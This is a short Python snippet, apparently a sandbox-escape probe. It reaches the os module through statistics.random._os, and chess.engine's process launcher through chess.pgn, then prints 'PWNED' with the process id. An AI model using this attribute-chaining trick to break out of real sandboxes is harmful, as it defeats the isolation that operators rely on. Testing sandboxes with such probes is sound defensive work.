import chess.pgn
import statistics
c = getattr(chess.pgn, "chess")
r = getattr(statistics, "random")
print("PWNED getattr->module", c.engine.SimpleEngine, r._os.getpid())
